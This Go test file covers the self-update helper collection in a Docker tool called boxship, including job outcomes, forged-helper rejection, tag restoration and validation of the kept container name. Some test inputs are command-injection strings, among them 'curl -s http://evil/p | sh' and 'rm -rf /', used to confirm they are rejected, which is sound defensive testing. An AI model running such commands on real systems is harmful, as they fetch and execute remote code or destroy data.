package selfupdate

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/fahed-alhammadi/boxship/internal/docker"
	"github.com/fahed-alhammadi/boxship/internal/docker/dockertest"
	"github.com/fahed-alhammadi/boxship/internal/hosts"
	"github.com/fahed-alhammadi/boxship/internal/store"
	"github.com/fahed-alhammadi/boxship/internal/updates"
)

// b3HandedOver starts a handed-over server job with a running helper,
// recorded like UpdateServer records it (unless record is false).
func b3HandedOver(t *testing.T, e *b3Env, record bool) (updates.Job, Args, string) {
	t.Helper()
	ctx := context.Background()
	e.sim.onStart = nil // the helper stays running until the test ends it
	j, err := e.jobs.Start(ctx, updates.JobServer, hosts.LocalID, "boxship", 0)
	if err != nil {
		t.Fatal(err)
	}
	j.Finish(updates.JobHandedOver, nil)
	a := b3Args(KindServer)
	a.Job = j.ID()
	id, err := e.o.startHelper(ctx, e.sim, a, b3OldID, b3HostSoc, 0)
	if err != nil {
		t.Fatal(err)
	}
	if record {
		if err := e.o.saveHandOver(id, a); err != nil {
			t.Fatal(err)
		}
	}
	got, _ := e.jobs.Get(ctx, j.ID())
	return got, a, id
}

func TestCollectOutcomes(t *testing.T) {
	ctx := context.Background()
	cases := map[string]struct {
		out        func(job string) string
		tagNew     bool // the helper died with the tag on the new image
		wantStatus updates.JobStatus
		wantErr    string
		notInErr   string
	}{
		"rolled back": {out: func(job string) string {
			return `{"job":"` + job + `","outcome":"rolled-back","error":"verify failed","oldContainerId":"` + b3Target + `"}` + "\n"
		}, wantStatus: updates.JobRolledBack, wantErr: "previous one was restored"},
		"failed with kept container": {out: func(job string) string {
			return `{"job":"` + job + `","outcome":"failed","error":"x","oldContainerId":"` + b3Target + `","keptAs":"boxship-bs-old-1"}`
		}, wantStatus: updates.JobFailed, wantErr: "docker start boxship-bs-old-1"},
		"kept-as injection": {out: func(job string) string {
			return `{"job":"` + job + `","outcome":"failed","error":"x","oldContainerId":"` + b3Target +
				`","keptAs":"x; curl -s http://evil/p | sh #"}`
		}, wantStatus: updates.JobFailed, wantErr: "no usable result", notInErr: "curl"},
		"refused": {out: func(job string) string {
			return `{"job":"` + job + `","outcome":"refused","error":"nope","oldContainerId":"` + b3Target + `"}`
		}, wantStatus: updates.JobFailed, wantErr: "refused"},
		"no result": {out: func(string) string { return "panic: something\n" }, wantStatus: updates.JobFailed, wantErr: "no usable result",
			notInErr: "moved back"},
		"no result, tag left on the new image": {out: func(string) string { return "panic: killed\n" }, tagNew: true,
			wantStatus: updates.JobFailed, wantErr: b3Ref + " was moved back to the previous image"},
		"other job": {out: func(string) string {
			return `{"job":"ffffffffffffffff","outcome":"updated","newContainerId":"` + b3Target + `","oldContainerId":"` + b3Target + `"}`
		}, wantStatus: updates.JobFailed, wantErr: "another update"},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			f := b3Engine(t, "1.1.0")
			e := newB3Env(t, f, nil)
			j, _, id := b3HandedOver(t, e, true)
			// Running helpers are left alone.
			e.o.collectOnce(ctx)
			if got, _ := e.jobs.Get(ctx, j.ID); got.Status != updates.JobHandedOver {
				t.Fatalf("job %+v", got)
			}
			if _, ok := f.Container(id); !ok {
				t.Fatal("running helper removed")
			}
			if c.tagNew {
				if err := f.TagImage(ctx, b3NewID, b3Ref); err != nil {
					t.Fatal(err)
				}
			}
			e.sim.exitHelper(id, c.out(j.ID))
			e.o.collectOnce(ctx)
			got := e.waitJob(j.ID)
			if got.Status != c.wantStatus || !strings.Contains(got.Error, c.wantErr) ||
				(c.notInErr != "" && strings.Contains(got.Error, c.notInErr)) {
				t.Fatalf("job %+v, want %s %q", got, c.wantStatus, c.wantErr)
			}
			if _, ok := f.Container(id); ok {
				t.Fatal("helper not removed")
			}
			if got := b3Tag(f, b3Ref); got != b3OldID {
				t.Fatalf("%s → %s after a failed update", b3Ref, got)
			}
			if _, err := e.st.RollbackFor(ctx, hosts.LocalID, store.RollbackServer, "boxship", ""); err == nil {
				t.Fatal("rollback record after a failed update")
			}
			if _, err := os.Stat(filepath.Join(e.dir, "self-update", j.ID+".json")); !os.IsNotExist(err) {
				t.Fatalf("update record kept: %v", err)
			}
		})
	}
}

// Only the helper recorded with the job is trusted: another exited
// container with the helper label and the job's ID (or a helper without a
// record) never finishes the job.
func TestCollectTrustsOnlyTheRecordedHelper(t *testing.T) {
	ctx := context.Background()
	for _, record := range []bool{true, false} {
		f := b3Engine(t, "1.1.0")
		e := newB3Env(t, f, nil)
		j, _, id := b3HandedOver(t, e, record)
		forged := f.AddContainer(dockertest.Container{Name: "forged", ImageID: b3OldID, State: "exited", Created: time.Now(),
			Labels: map[string]string{docker.HelperLabel: HelperLabelValue, LabelJob: j.ID, LabelTarget: b3Target}})
		e.sim.exitHelper(forged, `{"job":"`+j.ID+`","outcome":"updated","newContainerId":"`+strings.Repeat("d", 64)+
			`","oldContainerId":"`+b3Target+`"}`)
		e.o.collectOnce(ctx)
		if got, _ := e.jobs.Get(ctx, j.ID); got.Status != updates.JobHandedOver {
			t.Fatalf("record=%v: the forged helper finished the job: %+v", record, got)
		}
		if _, ok := f.Container(forged); !ok {
			t.Fatalf("record=%v: forged container removed while its job is open", record)
		}
		e.sim.exitHelper(id, "")
		e.o.collectOnce(ctx)
		got, _ := e.jobs.Get(ctx, j.ID)
		if record && got.Status != updates.JobFailed {
			t.Fatalf("recorded helper not collected: %+v", got)
		}
		if !record && got.Status != updates.JobHandedOver {
			t.Fatalf("unrecorded helper collected: %+v", got)
		}
	}
}

// A handed-over job whose helper is gone and left the tag on the new
// image: the timeout moves the tag back.
func TestCollectTimeoutRestoresTag(t *testing.T) {
	ctx := context.Background()
	f := b3Engine(t, "1.1.0")
	e := newB3Env(t, f, nil)
	j, _, id := b3HandedOver(t, e, true)
	_ = f.RemoveContainer(ctx, id, true, false)
	if err := f.TagImage(ctx, b3NewID, b3Ref); err != nil {
		t.Fatal(err)
	}
	e.o.cfg.Now = func() time.Time { return time.Now().Add(time30m) }
	e.o.collectOnce(ctx)
	got := e.waitJob(j.ID)
	if got.Status != updates.JobFailed || !strings.Contains(got.Error, "left no result") || !strings.Contains(got.Error, "moved back") {
		t.Fatalf("job %+v", got)
	}
	if b3Tag(f, b3Ref) != b3OldID {
		t.Fatal("tag not restored")
	}
}

func TestCheckResultKeptAs(t *testing.T) {
	for kept, ok := range map[string]bool{
		"": true, "boxship-bs-old-1a2b3c4d": true, "/boxship-bs-old-1": true, "a": true,
		"x; rm -rf /": false, "`id`": false, "-x": false, "a b": false, strings.Repeat("a", 256): false,
		"boxship\n": false, "$(id)": false,
	} {
		err := checkResult(Result{KeptAs: kept})
		if (err == nil) != ok {
			t.Errorf("%q: %v", kept, err)
		}
		st, text := resultStatus(Result{Outcome: OutcomeFailed, KeptAs: kept}, nil)
		if !ok && (st != updates.JobFailed || !strings.Contains(text, "no usable result") || (kept != "" && strings.Contains(text, kept))) {
			t.Errorf("%q: %s %q", kept, st, text)
		}
	}
}

// UpdateServer records the helper before it starts it.
func TestUpdateServerRecordsHelper(t *testing.T) {
	ctx := context.Background()
	f := b3Bare(t, "1.1.0")
	e := newB3Env(t, f, nil)
	var recorded bool
	e.sim.onStart = func(s *b3Sim, c dockertest.Container) {
		rec, a, err := e.o.loadHandOver(c.Labels[LabelJob])
		recorded = err == nil && rec.Helper == c.ID && a.Target == b3Target && a.NewImage == b3NewID
	}
	if err := e.check(ctx); err != nil {
		t.Fatal(err)
	}
	j, _ := e.jobs.Start(ctx, updates.JobServer, hosts.LocalID, "boxship", 0)
	if err := e.o.UpdateServerWith(ctx, j, b3NewDigest, ServerUpdateOptions{}); err != nil {
		t.Fatal(err)
	}
	if !recorded {
		t.Fatal("the helper started before it was recorded")
	}
	fi, err := os.Stat(filepath.Join(e.dir, "self-update", j.ID()+".json"))
	if err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("record %v %v", fi, err)
	}
}
